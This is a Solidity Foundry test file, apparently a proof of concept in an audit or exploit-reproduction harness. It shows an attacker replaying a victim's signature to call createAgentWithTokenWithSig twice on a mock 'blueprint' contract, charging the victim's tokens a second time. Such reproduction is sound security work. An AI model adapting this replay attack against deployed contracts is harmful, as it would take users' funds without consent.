// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_439_L09_r1 is ExhibitHarness {
    uint256 constant BOB_PK = 0xA11CE;
    address bob;
    address alice;
    bytes32 constant PID = bytes32(uint256(0x1234));
    string constant PROP = "base64proposal";
    string constant URL = "app.crestal.network";

    function _setup() private {
        bob = vm.addr(BOB_PK);
        alice = address(0xB0B);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(bob, 1000e18);
        vm.prank(bob);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sig() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PID, PROP, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(BOB_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        bob = vm.addr(BOB_PK);
        alice = address(0xB0B);
        _victim(bob);
        _attacker(alice);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();
        bytes memory sig = _sig();

        vm.prank(alice);
        blueprint.createAgentWithTokenWithSig(PID, PROP, address(0), URL, address(mockToken), sig);

        uint256 bobBefore = mockToken.balanceOf(bob);

        vm.prank(alice);
        bool ok = true;
        try blueprint.createAgentWithTokenWithSig(PID, PROP, address(0), URL, address(mockToken), sig) {
        } catch {
            ok = false;
        }

        assertTrue(ok, "replay reverted");
        assertLt(mockToken.balanceOf(bob), bobBefore, "no second charge");
    }
}
